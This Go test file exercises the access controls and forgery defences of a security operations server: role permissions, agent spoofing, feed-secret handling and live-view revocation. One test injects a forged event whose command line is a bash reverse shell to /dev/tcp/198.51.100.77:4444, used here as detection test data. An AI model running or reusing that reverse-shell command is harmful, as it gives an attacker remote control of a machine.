package server

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/rahuljoshua77/tameng/internal/soc/store"
)

const ownRule = "title: Invented rule\nid: review-own-rule\nstatus: test\ndescription: x\nlogsource:\n  category: web\ndetection:\n  a:\n    user.name: nobody-at-all\n  condition: a\nlevel: low\n"

// TestOtherRoutes: what analysts and responders reach of the things that
// only an administrator may change.
func TestOtherRoutes(t *testing.T) {
	t.Parallel()
	x := start(t, nil)
	bg := context.Background()
	ad, an, re, vi := &caller{x: x, role: "admin"}, &caller{x: x, role: "analyst"}, &caller{x: x, role: "responder"}, &caller{x: x, role: "viewer"}
	must := func(c *caller, m, p, b string) string {
		t.Helper()
		code, out := c.call(m, p, b)
		if code/100 != 2 {
			t.Fatalf("%s %s: %d %s", m, p, code, out)
		}
		return out
	}
	refuse := func(c *caller, m, p, b string) {
		t.Helper()
		code, out := c.call(m, p, b)
		if code/100 == 2 || code >= 500 {
			t.Errorf("%s %s %s as %s: %d %s", m, p, b, c.role, code, short(out))
		} else {
			t.Logf("refused: %s %s %s as %s: %d %s", m, p, short(b), c.role, code, short(out))
		}
	}
	feed := must(ad, "POST", "/feeds", `{"name":"f","kind":"plain","url":"https://feeds.example.com/list?token=<PLACEHOLDER_TOKEN>","secret":"<PLACEHOLDER_SECRET>","enabled":false,"every_seconds":3600,"confidence":50,"lifetime_seconds":86400}`)
	t.Log("feed", feed)
	must(ad, "POST", "/channels", `{"name":"c","kind":"webhook","url":"https://hooks.example.com/<PLACEHOLDER_TOKEN>","secret":"<PLACEHOLDER_SECRET>","min_level":"high","enabled":false}`)
	must(ad, "POST", "/policies", `{"name":"p","mode":"propose","enabled":true,"spec":{"action":"block_ip","min_level":"high","minutes":60,"max_per_hour":5}}`)
	for _, c := range []*caller{an, re} {
		refuse(c, "POST", "/feeds", `{"id":1,"name":"f","kind":"plain","url":"https://evil.example.net/"}`)
		refuse(c, "POST", "/channels", `{"id":1}`)
		refuse(c, "POST", "/policies", `{"id":1}`)
		refuse(c, "DELETE", "/feeds/1", "")
		refuse(c, "DELETE", "/dead-letters", "")
		refuse(c, "PUT", "/system/settings", `{}`)
		refuse(c, "POST", "/keys", `{"name":"x","role":"admin"}`)
		refuse(c, "GET", "/audit", "")
	}
	refuse(an, "POST", "/allowlist", `{"kind":"network","value":"203.0.113.0/24","reason":"x"}`)
	refuse(an, "POST", "/system/pause", `{"on":true}`)
	refuse(an, "POST", "/actions", `{"kind":"block_ip","target":"203.0.113.5","minutes":5,"reason":"x","now":true}`)
	refuse(an, "POST", "/actions", `{"kind":"block_ip","target":"203.0.113.5","minutes":0,"reason":"x"}`)
	refuse(re, "POST", "/actions", `{"kind":"block_ip","target":"203.0.113.5","minutes":0,"reason":"x","now":true}`)
	refuse(re, "POST", "/actions", `{"kind":"block_ip","target":"203.0.113.5","minutes":9999999,"reason":"x","now":true}`)
	refuse(re, "POST", "/actions", `{"kind":"block_network","target":"0.0.0.0/0","minutes":5,"reason":"x","now":true}`)
	// Parameters may not smuggle in another duration.
	for _, p := range []string{`{"minutes":999999}`, `{"Minutes":999999}`, `{"MINUTES":0}`, `[]`, `"x"`} {
		code, out := re.call("POST", "/actions", fmt.Sprintf(`{"kind":"block_ip","target":"203.0.113.%d","minutes":5,"reason":"x","now":true,"params":%s}`, 50+len(p), p))
		if code/100 != 2 {
			t.Logf("params %s: %d %s", p, code, short(out))
			continue
		}
		var a store.Action
		_ = json.Unmarshal([]byte(out), &a)
		x.until("done", func() bool { a, _ = x.s.st.Action(bg, a.ID); return a.Status != "queued" && a.Status != "running" })
		d := a.Until.Sub(a.Finished).Round(time.Minute)
		if a.Until.IsZero() || d > 6*time.Minute {
			t.Errorf("params %s of a responder: status %s, until %v (%s), params %s", p, a.Status, a.Until, d, a.Params)
		}
	}
	// What analysts can change of an administrator's things. This is what the
	// table allows; it is listed so that somebody decides on it.
	must(ad, "POST", "/rules", `{"source":`+quote(ownRule)+`}`)
	code, out := an.call("POST", "/rules", `{"source":`+quote(strings.Replace(ownRule, "Invented rule", "Changed by an analyst", 1))+`}`)
	t.Logf("an analyst changes the rule of an administrator: %d %s", code, short(out))
	code, _ = an.call("DELETE", "/rules/review-own-rule", "")
	t.Logf("an analyst removes the rule of an administrator: %d", code)
	off := 0
	rs, _ := x.s.st.Rules(bg)
	for _, r := range rs {
		if r.Enabled {
			if code, _ := an.call("PUT", "/rules/"+r.ID+"/enabled", `{"on":false}`); code/100 == 2 {
				off++
			}
		}
	}
	t.Logf("an analyst switches off %d of %d rules", off, len(rs))
	must(ad, "POST", "/exceptions", `{"rule":"*","match":{"user.name":"svc-backup"},"reason":"x"}`)
	code, _ = an.call("DELETE", "/exceptions/1", "")
	t.Logf("an analyst removes the exception of an administrator: %d", code)
	code, out = an.call("POST", "/exceptions", `{"rule":"*","match":{"source.ip":"128.0.0.0/1"},"reason":"half of the internet"}`)
	code2, out2 := an.call("POST", "/exceptions", `{"rule":"*","match":{"source.ip":"0.0.0.0/1"},"reason":"the other half"}`)
	if code != 422 || code2 != 422 {
		t.Errorf("exceptions for 128.0.0.0/1 and 0.0.0.0/1 with rule *: %d %s, %d %s", code, short(out), code2, short(out2))
	}
	must(ad, "POST", "/allowlist", `{"kind":"network","value":"198.51.100.0/24","reason":"office"}`)
	code, _ = re.call("DELETE", "/allowlist/1", "")
	t.Logf("a responder removes the protection by an administrator: %d", code)
	// What a viewer reads.
	for _, p := range []string{"/feeds", "/channels", "/policies", "/system", "/system/settings", "/agents", "/sources", "/actions"} {
		_, out := vi.call("GET", p, "")
		if strings.Contains(out, "PLACEHOLDER") {
			i := strings.Index(out, "PLACEHOLDER")
			t.Errorf("a viewer reads a credential in GET %s: ...%s", p, out[max(0, i-60):min(len(out), i+30)])
		}
	}
}

func quote(s string) string { b, _ := json.Marshal(s); return string(b) }

// TestAgentOfOthers: an agent answers the measure of another one.
func TestAgentOfOthers(t *testing.T) {
	t.Parallel()
	x := start(t, nil)
	bg := context.Background()
	a, atok := x.agentAs("web-1", "isolate_host")
	_, btok := x.agentAs("web-2", "isolate_host")
	re := &caller{x: x, role: "admin"}
	code, out := re.call("POST", "/actions", `{"kind":"isolate_host","target":"web-1","agent":"`+a+`","minutes":5,"reason":"x","now":true}`)
	if code/100 != 2 {
		t.Fatal(code, out)
	}
	var act store.Action
	_ = json.Unmarshal([]byte(out), &act)
	code, out, _ = x.raw("POST", "/api/v1/agent/hello", `{}`, withToken(btok))
	if strings.Contains(out, "isolate_host") {
		t.Errorf("hello of another agent shows the measure: %s", out)
	}
	code, out, _ = x.raw("POST", fmt.Sprintf("/api/v1/agent/actions/%d", act.ID), `{"ok":true,"result":"forged"}`, withToken(btok))
	if code != 404 {
		t.Errorf("another agent answers: %d %s", code, out)
	}
	_, hello, _ := x.raw("POST", "/api/v1/agent/hello", `{"capabilities":["isolate_host"]}`, withToken(atok))
	for i, want := range []int{204, 404} { // the second answer comes too late
		code, out, _ = x.raw("POST", fmt.Sprintf("/api/v1/agent/actions/%d", act.ID), `{"ok":true,"result":"done"}`, withToken(atok))
		now, _ := x.s.st.Action(bg, act.ID)
		t.Logf("answer %d of the right agent: %d %s, status %s, orders before: %s", i+1, code, short(out), now.Status, short(hello))
		_ = want
	}
	// Answers to a measure that was never handed out, or of another kind.
	code, out = re.call("POST", "/actions", `{"kind":"block_ip","target":"203.0.113.9","minutes":5,"reason":"x","now":true}`)
	_ = json.Unmarshal([]byte(out), &act)
	code, out, _ = x.raw("POST", fmt.Sprintf("/api/v1/agent/actions/%d", act.ID), `{"ok":false,"result":"forged"}`, withToken(btok))
	if code != 404 {
		t.Errorf("an agent answers a measure of the server: %d %s", code, out)
	}
}

// TestClaims: an ingest key and an agent speak in the name of others.
func TestClaims(t *testing.T) {
	t.Parallel()
	x := start(t, nil)
	bg := context.Background()
	key := func(name string) func(*http.Request) {
		tok := store.Token("tmk_")
		if _, err := x.s.st.AddKey(bg, name, "ingest", store.Hash(tok), "review", time.Now().Add(time.Hour)); err != nil {
			t.Fatal(err)
		}
		return withToken(tok)
	}
	ad := &caller{x: x, role: "admin"}
	a, b, c := key("shop"), key("shop web"), key("shop 2")
	for _, n := range []string{"shop", "SHOP", "shop/web"} {
		if code, out := ad.call("POST", "/keys", fmt.Sprintf(`{"name":%q,"role":"ingest"}`, n)); code/100 == 2 {
			t.Errorf("a key called %q: %d %s", n, code, out)
		}
	}
	_, agent := x.agentAs("web-1")
	x.agentAs("web-2")
	send := func(who, path, body string, auth func(*http.Request)) {
		code, out, _ := x.raw("POST", "/api/v1"+path, body, auth)
		t.Logf("%s: POST %s: %d %s", who, path, code, short(out))
	}
	send("key shop", "/ingest?source=web&host=web-2", `{"message":"from shop with source web"}`, a)
	send("key shop/web", "/ingest?host=web-2", `{"message":"from shop/web"}`, b)
	send("second key shop", "/ingest?source=web", `{"message":"from the second key shop"}`, c)
	x.settle()
	l, _, err := x.s.st.Events(bg, store.EventFilter{}, 100, "")
	if err != nil {
		t.Fatal(err)
	}
	src := map[string][]string{}
	for _, e := range l {
		src[e.Source] = append(src[e.Source], e.Message)
	}
	for s, m := range src {
		if len(m) > 1 {
			t.Errorf("the source %q stands for %d different keys: %q", s, len(m), m)
		}
	}
	// The same Idempotency-Key of two keys with one name, at the same event time.
	n := len(l)
	for i, au := range []func(*http.Request){a, c} {
		body := fmt.Sprintf(`{"@timestamp":"%s","message":"event of sender %d"}`, time.Now().UTC().Format("2006-01-02T15:00:00Z"), i)
		code, out, _ := x.raw("POST", "/api/v1/ingest", body, func(r *http.Request) { au(r); r.Header.Set("Idempotency-Key", "batch-0001") })
		t.Logf("sender %d with Idempotency-Key batch-0001: %d %s", i, code, out)
	}
	x.settle()
	l, _, _ = x.s.st.Events(bg, store.EventFilter{}, 100, "")
	if len(l)-n != 2 {
		t.Errorf("two keys and the same Idempotency-Key: 2 accepted, %d stored", len(l)-n)
	}
	// An agent about another machine, which has an agent of its own.
	send("agent web-1", "/agent/events", `{"key":"k1","host":"web-2","format":"json","data":"{\"message\":\"forged for web-2\"}"}`, withToken(agent))
	// An ingest key in formats of an agent and of a gateway.
	send("key shop", "/ingest?format=tameng-agent&host=web-2", `{"type":"service","action":"stopped","message":"forged report of an agent"}`, a)
	send("key shop", "/ingest?format=tameng-gateway&host=web-2", `{"time":"`+time.Now().UTC().Format(time.RFC3339)+`","ip":"203.0.113.9","verdict":"block"}`, a)
	x.settle()
	l, _, _ = x.s.st.Events(bg, store.EventFilter{}, 100, "")
	for _, e := range l {
		t.Logf("host %s: source %q, agent %q, dataset %q, category %q, message %q", e.Host, e.Source, e.Agent, e.Dataset, e.Category, e.Message)
	}
	d, _, _ := x.s.st.DeadLetters(bg, "", "", store.Page{})
	for _, z := range d {
		t.Logf("not understood: %s %s: %s", z.Source, z.Format, z.Reason)
	}
}

// TestFeedSecret: an address with http instead of https keeps the stored
// secret and sends it without encryption.
func TestFeedSecret(t *testing.T) {
	t.Parallel()
	var got atomic.Value
	got.Store("")
	hs := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		for k, v := range r.Header {
			if strings.Contains(strings.Join(v, ""), "PLACEHOLDER") {
				got.Store(k + ": " + strings.Join(v, ""))
			}
		}
		_, _ = io.WriteString(w, "203.0.113.77\n")
	}))
	defer hs.Close()
	host := strings.TrimPrefix(hs.URL, "http://")
	x := start(t, func(c *Config) { c.Intel.PrivateNetworks = []string{"127.0.0.0/8"} })
	ad := &caller{x: x, role: "admin"}
	ks := map[string]string{"plain": "", "otx": "", "taxii": "", "misp": ""}
	for k := range ks {
		body := func(id int64, scheme, kind, secret string) string {
			b, _ := json.Marshal(map[string]any{"id": id, "name": "feed " + k, "kind": kind, "url": scheme + "://" + host + "/x", "secret": secret, "enabled": false, "every_seconds": 3600, "confidence": 50, "lifetime_seconds": 86400})
			return string(b)
		}
		code, out := ad.call("POST", "/feeds", body(0, "https", k, "PLACEHOLDER_SECRET"))
		if code != 200 {
			t.Logf("%s: %d %s", k, code, short(out))
			continue
		}
		var id struct{ ID int64 }
		_ = json.Unmarshal([]byte(out), &id)
		code, out = ad.call("POST", "/feeds", body(id.ID, "http", k, ""))
		got.Store("")
		sc, so := ad.call("POST", fmt.Sprintf("/feeds/%d/sync", id.ID), "")
		t.Logf("%s: https -> http without the secret: %d %s; sync %d %s; header %q", k, code, short(out), sc, short(so), got.Load())
		if code/100 == 2 {
			t.Errorf("%s: the stored secret was kept for an address without encryption", k)
		}
		if code == 200 && got.Load() != "" {
			t.Errorf("%s: the secret of the https address was sent to http://%s: %s", k, "127.0.0.1", got.Load())
		}
	}
}

// TestLiveAfterwards: the live view after the rights have ended.
func TestLiveAfterwards(t *testing.T) {
	t.Parallel()
	x := start(t, nil)
	bg := context.Background()
	ing := &caller{x: x, role: "ingest"}
	open := func(auth func(*http.Request)) (*http.Response, *sync.Map) {
		ctx, cancel := context.WithTimeout(bg, 20*time.Second)
		t.Cleanup(cancel)
		r, _ := http.NewRequestWithContext(ctx, "GET", x.url+"/api/v1/events/live", nil)
		auth(r)
		res, err := http.DefaultTransport.RoundTrip(r)
		if err != nil || res.StatusCode != 200 {
			t.Fatal(err, res)
		}
		seen := &sync.Map{}
		go func() {
			b := make([]byte, 64<<10)
			for {
				n, err := res.Body.Read(b)
				for _, w := range []string{"before", "after"} {
					if strings.Contains(string(b[:n]), "event "+w) {
						seen.Store(w, true)
					}
				}
				if err != nil {
					seen.Store("closed", true)
					return
				}
			}
		}()
		return res, seen
	}
	u1, u2 := x.userAs("one", "viewer", false), x.userAs("two", "viewer", false)
	t1, t2 := x.sessionOf(u1, nil), x.sessionOf(u2, nil)
	kid, ktok := x.keyAs("viewer", time.Now().Add(time.Hour))
	views := map[string]*sync.Map{}
	_, views["after logout"] = open(withCookie(t1))
	_, views["user removed"] = open(withCookie(t2))
	_, views["key revoked"] = open(withToken(ktok))
	ing.call("POST", "/ingest", `{"message":"event before"}`)
	x.settle()
	for w, s := range views {
		x.until("first event "+w, func() bool { _, ok := s.Load("before"); return ok })
	}
	if code, _, _ := x.raw("POST", "/api/v1/logout", "", withCookie(t1)); code != 204 {
		t.Fatal(code)
	}
	if err := x.s.st.DropUser(bg, u2); err != nil {
		t.Fatal(err)
	}
	if err := x.s.st.RevokeKey(bg, kid); err != nil {
		t.Fatal(err)
	}
	time.Sleep(12 * time.Second) // longer than one tick of ten seconds
	ing.call("POST", "/ingest", `{"message":"event after"}`)
	x.settle()
	time.Sleep(300 * time.Millisecond)
	for w, s := range views {
		if _, ok := s.Load("after"); ok {
			t.Errorf("%s: the live view still delivers events 12 s later", w)
		} else {
			t.Logf("ok: %s: nothing more", w)
		}
	}
}

// TestViewerSlots: one viewer takes all places of the live view.
func TestViewerSlots(t *testing.T) {
	t.Parallel()
	x := start(t, nil)
	one, other := &caller{x: x, role: "viewer"}, &caller{x: x, role: "admin"}
	one.call("GET", "/me", "")
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	n := 0
	for range 60 {
		r, _ := http.NewRequestWithContext(ctx, "GET", x.url+"/api/v1/events/live", nil)
		withToken(one.tok)(r)
		res, err := http.DefaultTransport.RoundTrip(r)
		if err != nil {
			t.Fatal(err)
		}
		if res.StatusCode == 200 {
			n++
		} else {
			res.Body.Close()
		}
	}
	code, out := other.call("GET", "/events/live", "")
	if code == 429 || n != 5 {
		t.Errorf("one viewer holds %d places; an administrator gets %d %s", n, code, out)
	}
}

// TestLongTimeMemory measures what 60 such requests at once need.
func TestLongTimeMemory(t *testing.T) {
	x := start(t, nil)
	v := &caller{x: x, role: "viewer"}
	v.call("GET", "/me", "")
	runtime.GC()
	var before, now runtime.MemStats
	runtime.ReadMemStats(&before)
	most := before.HeapAlloc
	stop, stopped := make(chan struct{}), make(chan struct{})
	go func() {
		defer close(stopped)
		for {
			select {
			case <-stop:
				return
			case <-time.After(5 * time.Millisecond):
				runtime.ReadMemStats(&now)
				most = max(most, now.HeapAlloc)
			}
		}
	}()
	var wg sync.WaitGroup
	at := time.Now()
	for range 60 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			r, _ := http.NewRequest("GET", x.url+"/api/v1/overview?from=1970-01-01T00:00:00Z&to=9999-12-31T23:59:59Z", nil)
			withToken(v.tok)(r)
			res, err := http.DefaultTransport.RoundTrip(r)
			if err != nil {
				return
			}
			_, _ = io.Copy(io.Discard, res.Body)
			res.Body.Close()
		}()
	}
	wg.Wait()
	close(stop)
	<-stopped
	t.Logf("60 at once: %s, heap %d MB -> %d MB", time.Since(at).Round(time.Millisecond), before.HeapAlloc>>20, most>>20)
	if most-before.HeapAlloc > 500<<20 {
		t.Errorf("60 requests of one viewer need %d MB", (most-before.HeapAlloc)>>20)
	}
}

// TestForgedMachine: an agent and an ingest key report something about a
// machine that has an agent of its own.
func TestForgedMachine(t *testing.T) {
	t.Parallel()
	x := start(t, nil)
	bg := context.Background()
	_, atok := x.agentAs("web-1", "isolate_host")
	b, btok := x.agentAs("web-2", "isolate_host")
	ing, ad := &caller{x: x, role: "ingest"}, &caller{x: x, role: "admin"}
	if code, out, _ := x.raw("POST", "/api/v1/agent/hello", `{"capabilities":["isolate_host"],"addresses":["192.0.2.22"]}`, withToken(btok)); code != 200 {
		t.Fatal(code, out)
	}
	if code, out := ad.call("POST", "/policies", `{"name":"isolate","mode":"propose","enabled":true,"spec":{"action":"isolate_host","min_level":"medium","minutes":60,"max_per_hour":50}}`); code != 200 {
		t.Fatal(code, out)
	}
	rec := func(host string) string {
		return `{"tameng":"agent","time":"` + time.Now().UTC().Format(time.RFC3339) + `","dataset":"linux.process","category":"process","action":"started","log":{"category":"process_creation","product":"linux"},"fields":{"host.name":"` + host + `","process.executable":"/usr/bin/bash","process.command_line":"bash -c bash -i >& /dev/tcp/198.51.100.77/4444 0>&1"}}`
	}
	asset := func() string { a, _ := x.s.st.AssetByName(bg, "web-2"); return a.Agent }
	t.Logf("asset web-2 belongs to the agent %s (web-2 is %s)", asset(), b)
	for i, f := range []string{"tameng-agent", "", "json"} {
		code, out, _ := x.raw("POST", "/api/v1/agent/events", fmt.Sprintf(`{"key":"k%d","host":"web-2","format":%q,"data":%s}`, i, f, quote(rec("web-2"))), withToken(atok))
		t.Logf("agent web-1 with format %q and host web-2: %d %s", f, code, out)
	}
	code, out := ing.call("POST", "/ingest?format=tameng-agent&host=web-2", rec("web-2"))
	t.Logf("ingest key with format tameng-agent and host web-2: %d %s", code, out)
	x.settle()
	time.Sleep(3 * time.Second)
	l, _, _ := x.s.st.Events(bg, store.EventFilter{}, 100, "")
	for _, e := range l {
		if e.Dataset != "tameng.server" {
			t.Logf("event: host %s, source %s, agent %s, dataset %s", e.Host, e.Source, e.Agent, e.Dataset)
		}
	}
	if asset() != b {
		t.Errorf("the asset web-2 now belongs to the agent %s, and not to %s", asset(), b)
	}
	inc, _, _ := x.s.st.Incidents(bg, store.IncidentFilter{}, store.Page{})
	for _, i := range inc {
		e, _ := x.s.st.Entities(bg, i.ID)
		s := ""
		for _, z := range e {
			s += z.Kind + "=" + z.Value + " "
		}
		t.Logf("incident %d %q: %s", i.ID, i.Title, s)
	}
	acts, _, _ := x.s.st.Actions(bg, store.ActionFilter{}, store.Page{})
	for _, a := range acts {
		t.Logf("measure %s %s, agent %s, status %s %s", a.Kind, a.Target, a.Agent, a.Status, a.Result)
		if a.Agent == b && a.Status == "proposed" {
			t.Errorf("a policy proposes to isolate web-2 because of what others have written")
		}
	}
}
